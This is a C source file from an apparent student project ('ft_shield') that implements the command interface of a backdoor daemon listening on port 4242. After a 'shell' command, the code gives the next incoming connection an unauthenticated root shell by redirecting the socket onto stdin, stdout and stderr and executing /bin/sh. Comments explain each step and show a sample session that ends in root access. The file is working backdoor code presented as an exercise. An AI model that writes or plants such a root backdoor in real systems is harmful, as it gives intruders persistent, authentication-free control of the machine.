/*
** ==========================================================================
** ft_shield_shell.c - Command interface and root shell spawning
** ==========================================================================
**
** SUBJECT REQUIREMENT:
**   "When connection is established with a client, the daemon must offer
**    to launch a shell with root rights. You will not be able to access
**    the shell with the shell command."
**
** INTERPRETATION:
**   After authentication, the client gets a custom command prompt ($>).
**   The `shell` command does NOT give a shell on the same connection.
**   Instead, it sets a flag so the NEXT connection to port 4242 gets
**   a direct root shell (bypassing authentication).
**
** SUBJECT EXAMPLE:
**   $ nc localhost 4242
**   Keycode: 4242
**   $> shell
**   Spawning shell on port 4242
**   (user opens new terminal)
**   $ nc localhost 4242
**   id
**   uid=0(root) gid=0(root) groups=0(root)
**   exit
**
** CORRECTION CHECK:
**   "Launch the command to open the second shell with root rights."
**   "When quitting the reverse shell, connection shuts correctly."
*/

#include "ft_shield.h"

/* Help text displayed when user types '?' or 'help' at the $> prompt */
static const char	*g_help_text =
	"?        show help\n"
	"shell    Spawn remote shell on 4242\n"
	"quit     disconnect\n";

/* ======================================================================= */
/*  ft_shield_command_loop                                                  */
/* ======================================================================= */
/*
** Interactive command interface after successful authentication.
**
** Provides a "$> " prompt and accepts commands:
**   ?     / help  - Display available commands.
**   shell         - Set the shell_ready flag in shared memory.
**                   The NEXT connection to 4242 gets a root shell.
**   quit  / exit  - Close this connection cleanly.
**
** SHARED MEMORY:
**   The shell_ready flag is in g_daemon.shared (mmap MAP_SHARED).
**   When we set shell_ready = 1, the parent's accept loop can see it.
**   The next fork'd child checks this flag and provides root shell
**   instead of the normal auth flow.
**
** @param client_fd  Client socket fd.
*/
void	ft_shield_command_loop(int client_fd)
{
	char		buf[BUFFER_SIZE];
	int			n;
	const char	*prompt = "$> ";
	const char	*shell_msg = "Spawning shell on port 4242\n";
	const char	*unknown_msg = "Unknown command\n";

	/* Send initial prompt */
	ft_shield_send(client_fd, prompt, strlen(prompt));

	while (1)
	{
		/* Clear buffer and receive input */
		memset(buf, 0, sizeof(buf));
		n = ft_shield_recv(client_fd, buf, sizeof(buf));

		/* Client disconnected or error → exit loop */
		if (n <= 0)
			break ;

		/* Strip trailing newline and carriage return (netcat sends \n) */
		while (n > 0 && (buf[n - 1] == '\n' || buf[n - 1] == '\r'))
		{
			n--;
			buf[n] = '\0';
		}

		/*
		** COMMAND: ? or help
		** Display the list of available commands.
		*/
		if (strcmp(buf, "?") == 0 || strcmp(buf, "help") == 0)
		{
			ft_shield_send(client_fd, g_help_text, strlen(g_help_text));
		}

		/*
		** COMMAND: shell
		** Set the shell_ready flag in shared memory.
		** The daemon's accept loop will see this flag and provide
		** a root shell to the NEXT incoming connection.
		*/
		else if (strcmp(buf, "shell") == 0)
		{
			if (g_daemon.shared)
				g_daemon.shared->shell_ready = 1;
			ft_shield_send(client_fd, shell_msg, strlen(shell_msg));
		}

		/*
		** COMMAND: quit or exit
		** Close the connection cleanly.
		*/
		else if (strcmp(buf, "quit") == 0 || strcmp(buf, "exit") == 0)
		{
			break ;
		}

		/*
		** UNKNOWN COMMAND: anything else (non-empty)
		** Inform the client; do not execute arbitrary commands.
		*/
		else if (n > 0)
		{
			ft_shield_send(client_fd, unknown_msg, strlen(unknown_msg));
		}

		/* Re-display prompt for next input */
		ft_shield_send(client_fd, prompt, strlen(prompt));
	}
}

/* ======================================================================= */
/*  ft_shield_root_shell                                                    */
/* ======================================================================= */
/*
** Provides a direct root shell over the client socket.
**
** Called when a new connection arrives while the shell_ready flag is set.
** This function is called in a forked child process.
**
** STEPS:
**   1. dup2() the client_fd onto stdin, stdout, stderr.
**      This redirects all I/O through the network socket.
**   2. Close the original client_fd (no longer needed after dup2).
**   3. execl() /bin/sh — replaces this process with a shell.
**      The shell's I/O goes through the socket to the remote client.
**   4. The client sees a root shell prompt and can run commands.
**   5. When the client types 'exit', the shell exits, the forked
**      child terminates, and the parent's SIGCHLD reaping handles
**      cleanup.
**
** SECURITY NOTE:
**   The shell runs with the daemon's privileges (root).
**   This is the intended behavior per the subject:
**   "the daemon must offer to launch a shell with root rights."
**
** WHY execl() AND NOT system():
**   execl() replaces the current process image entirely.
**   The forked child becomes /bin/sh. When the shell exits,
**   the child process exits. No zombie, no leftover state.
**
** @param client_fd  Client socket fd to redirect shell I/O through.
*/
void	ft_shield_root_shell(int client_fd)
{
	/*
	** dup2(oldfd, newfd): duplicate oldfd onto newfd.
	**
	** After these three calls:
	**   fd 0 (stdin)  → reads from client socket
	**   fd 1 (stdout) → writes to client socket
	**   fd 2 (stderr) → writes to client socket
	**
	** Any data the shell reads comes from the remote client.
	** Any data the shell writes goes to the remote client.
	*/
	dup2(client_fd, STDIN_FILENO);
	dup2(client_fd, STDOUT_FILENO);
	dup2(client_fd, STDERR_FILENO);

	/* Close original fd if it's not one of 0, 1, 2 */
	if (client_fd > STDERR_FILENO)
		close(client_fd);

	/*
	** execl(path, arg0, ..., NULL):
	**   Replace current process image with /bin/sh.
	**   arg0 is conventionally the program name.
	**   NULL terminates the argument list.
	**
	** On success, this function never returns.
	** On failure, we _exit() to avoid returning to the daemon code.
	*/
	execl(DEFAULT_SHELL, DEFAULT_SHELL, NULL);

	/* If execl fails, exit silently (no error output per subject) */
	_exit(1);
}
